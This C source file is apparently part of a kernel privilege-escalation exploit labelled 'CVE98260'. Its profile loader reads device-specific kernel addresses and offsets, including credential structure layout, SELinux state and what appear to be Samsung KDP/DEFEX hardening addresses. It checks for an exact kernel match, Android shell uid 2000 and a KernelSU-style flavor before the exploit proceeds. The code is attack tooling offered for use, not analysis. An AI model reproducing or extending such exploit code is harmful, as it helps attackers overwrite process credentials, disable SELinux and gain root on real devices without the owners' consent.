#define _GNU_SOURCE
#include <ctype.h>
#include <errno.h>
#include <fcntl.h>
#include <limits.h>
#include <stdarg.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <sys/utsname.h>
#include <unistd.h>

#include "profile.h"

struct cve98260_profile g_profile;
const struct cve98260_profile *cve98260_active_profile;
static int g_profile_loaded;

static int read_small_file(const char *path, char *out, size_t cap)
{
    int fd = open(path, O_RDONLY | O_CLOEXEC);
    ssize_t n;
    size_t off = 0;

    if (fd < 0 || cap < 2)
        return -1;
    while (off + 1 < cap) {
        n = read(fd, out + off, cap - 1 - off);
        if (n < 0 && errno == EINTR)
            continue;
        if (n < 0) {
            close(fd);
            return -1;
        }
        if (n == 0)
            break;
        off += (size_t)n;
    }
    close(fd);
    out[off] = '\0';
    return (int)off;
}

static int same_boot_marker_present(const char *path)
{
    char marker[128], boot[128], *p;
    size_t a, b;

    if (!path || !*path || access(path, F_OK) != 0)
        return 0;
    if (read_small_file(path, marker, sizeof(marker)) < 0)
        return 1;
    if (read_small_file("/proc/sys/kernel/random/boot_id", boot, sizeof(boot)) < 0)
        return 1;
    a = strcspn(marker, " \t\r\n");
    marker[a] = '\0';
    b = strcspn(boot, " \t\r\n");
    boot[b] = '\0';
    p = marker;
    return p[0] && strcmp(p, boot) == 0;
}

enum {
    K_RELEASE = 0, K_VERSION, K_LABEL,
    K_TIMER_SITE, K_TIMER_ALLOC,
    K_CRED_LOW21, K_CRED_REQ, K_CRED_ALLOC, K_CRED_UID_OFF,
    K_SELINUX_STATE, K_KDP_RO_CRED, K_DEFEX_HASH,
    K_VERIFIED, K_T_KMEM, K_T_KMALLOC, K_T_PFREE, K_T_PALLOC,
    K_COUNT
};

static int key_index(const char *k)
{
    static const char *const names[K_COUNT] = {
        "release", "version", "label",
        "timer_site", "timer_alloc",
        "cred_low21", "cred_req", "cred_alloc", "cred_uid_off",
        "selinux_state", "kdp_ro_cred", "defex_creds_fast_hash",
        "verified", "trace_kmem_alloc", "trace_kmalloc",
        "trace_mm_page_free", "trace_mm_page_alloc",
    };
    int i;
    for (i = 0; i < K_COUNT; i++)
        if (strcmp(k, names[i]) == 0)
            return i;
    return -1;
}

static int parse_u64(const char *s, unsigned long long *out)
{
    char *end = NULL;
    unsigned long long v;

    if (!s || !*s || *s == '-' || isspace((unsigned char)*s))
        return -1;
    errno = 0;
    v = strtoull(s, &end, 0);
    if (errno != 0 || !end || *end != '\0')
        return -1;
    *out = v;
    return 0;
}

static int canonical_kva(unsigned long long v)
{
    return (v >> 32) == 0xffffffc0ULL;
}

const struct cve98260_profile *cve98260_profile_load(void)
{
    char text[16384];
    const char *path = getenv("CVE98260_PROFILE");
    const char *mode, *flavor;
    unsigned long long vals[K_COUNT];
    char *lines[256];
    unsigned seen = 0;
    int nlines = 0, i;
    struct utsname u;
    struct cve98260_profile p;

    if (g_profile_loaded)
        return cve98260_active_profile;
    g_profile_loaded = 1;

    if (!path || !*path) {
        printf("[-] profile: CVE98260_PROFILE is required\n");
        return NULL;
    }
    if (read_small_file(path, text, sizeof(text)) < 0) {
        printf("[-] profile: cannot read %s\n", path);
        return NULL;
    }
    memset(&p, 0, sizeof(p));

    char *save = NULL;
    for (char *tok = strtok_r(text, "\n", &save); tok; tok = strtok_r(NULL, "\n", &save)) {
        if (nlines >= 256)
            return NULL;
        lines[nlines++] = tok;
    }
    for (i = 0; i < nlines; i++) {
        char *line = lines[i];
        char *eq, *k, *v, *end;
        int ki;

        while (*line && isspace((unsigned char)*line)) line++;
        if (!*line || *line == '#')
            continue;
        eq = strchr(line, '=');
        if (!eq)
            return NULL;
        *eq = '\0';
        k = line;
        v = eq + 1;
        end = k + strlen(k);
        while (end > k && isspace((unsigned char)end[-1])) *--end = '\0';
        while (*v && isspace((unsigned char)*v)) v++;
        end = v + strlen(v);
        while (end > v && (isspace((unsigned char)end[-1]) || *end == '\r')) *--end = '\0';
        if (!k[0] || !v[0])
            return NULL;
        ki = key_index(k);
        if (ki < 0)
            return NULL;
        if (seen & (1u << ki))
            return NULL;
        seen |= (1u << ki);

        switch (ki) {
        case K_RELEASE: case K_VERSION: case K_LABEL: {
            char *dst = ki == K_RELEASE ? p.release : (ki == K_VERSION ? p.version : p.label);
            size_t cap = ki == K_RELEASE ? sizeof(p.release) : (ki == K_VERSION ? sizeof(p.version) : sizeof(p.label));
            size_t n = strlen(v), j;
            if (n == 0 || n >= cap) return NULL;
            for (j = 0; j < n; j++) {
                unsigned char c = (unsigned char)v[j];
                if (c < 0x20 || c == 0x7f) return NULL;
            }
            memcpy(dst, v, n + 1);
            break;
        }
        default:
            if (parse_u64(v, &vals[ki]) != 0)
                return NULL;
            break;
        }
    }

    /* Every field must be explicitly present in the staged profile. */
    if (seen != ((1u << K_COUNT) - 1u)) {
        printf("[-] profile: missing required fields (seen=%#x)\n", seen);
        return NULL;
    }

    if (vals[K_VERIFIED] > 1 || vals[K_CRED_UID_OFF] > 0xffffffffULL ||
        vals[K_KDP_RO_CRED] > 1 || vals[K_T_KMEM] > 0xffffffffULL ||
        vals[K_T_KMALLOC] > 0xffffffffULL || vals[K_T_PFREE] > 0xffffffffULL ||
        vals[K_T_PALLOC] > 0xffffffffULL)
        return NULL;

    p.verified = (int)vals[K_VERIFIED];
    p.trace_kmem_alloc = (unsigned)vals[K_T_KMEM];
    p.trace_kmalloc = (unsigned)vals[K_T_KMALLOC];
    p.trace_mm_page_free = (unsigned)vals[K_T_PFREE];
    p.trace_mm_page_alloc = (unsigned)vals[K_T_PALLOC];
    p.timer_site = vals[K_TIMER_SITE];
    p.timer_low21 = p.timer_site & 0x1fffffULL;
    p.timer_alloc = vals[K_TIMER_ALLOC];
    p.cred_low21 = vals[K_CRED_LOW21];
    p.cred_req = vals[K_CRED_REQ];
    p.cred_alloc = vals[K_CRED_ALLOC];
    p.selinux_state = vals[K_SELINUX_STATE];
    p.cred_uid_off = (unsigned)vals[K_CRED_UID_OFF];
    p.kdp_ro_cred = (unsigned)vals[K_KDP_RO_CRED];
    p.defex_creds_fast_hash = vals[K_DEFEX_HASH];

    if (uname(&u) != 0)
        return NULL;
    if (strcmp(p.release, u.release) != 0) {
        printf("[-] profile: release mismatch got=%s want=%s\n", u.release, p.release);
        return NULL;
    }
    if (strcmp(p.version, u.version) != 0) {
        printf("[-] profile: uname version mismatch got=[%s] want=[%s]\n", u.version, p.version);
        return NULL;
    }
    if (getuid() != 2000 || geteuid() != 2000) {
        printf("[-] profile: requires shell uid 2000, got ruid=%d euid=%d\n",
               (int)getuid(), (int)geteuid());
        return NULL;
    }
    mode = getenv("CVE_KSU_MODE");
    flavor = getenv("RMGU_FLAVOR");
    if (!mode || strcmp(mode, "1") != 0 || !flavor ||
        (strcmp(flavor, "kernelsu") != 0 && strcmp(flavor, "kernelsu-next") != 0 &&
         strcmp(flavor, "resukisu") != 0 && strcmp(flavor, "kowsu") != 0 &&
         strcmp(flavor, "sukisu") != 0)) {
        printf("[-] profile: requires RMGU bridge mode with a supported flavor\n");
        return NULL;
    }
    if (same_boot_marker_present(getenv("CVE_PARKED_FILE"))) {
        printf("[-] profile: same-boot PARKED marker present; full reboot required\n");
        return NULL;
    }

    if (!canonical_kva(p.timer_site) || !canonical_kva(p.selinux_state) ||
        (p.defex_creds_fast_hash && !canonical_kva(p.defex_creds_fast_hash)) ||
        !p.timer_alloc || p.timer_alloc > 0x4000 ||
        !p.cred_req || p.cred_alloc < p.cred_req || p.cred_alloc > 0x1000 ||
        (p.cred_uid_off != 4 && p.cred_uid_off != 8) ||
        p.kdp_ro_cred != 1) {
        printf("[-] profile: invalid layout/address values\n");
        return NULL;
    }

    g_profile = p;
    cve98260_active_profile = &g_profile;
    printf("[precheck] exact RMGU A17 profile loaded: %s (%s) flavor=%s verified=%d\n",
           p.release, p.label, flavor, p.verified);
    return cve98260_active_profile;
}
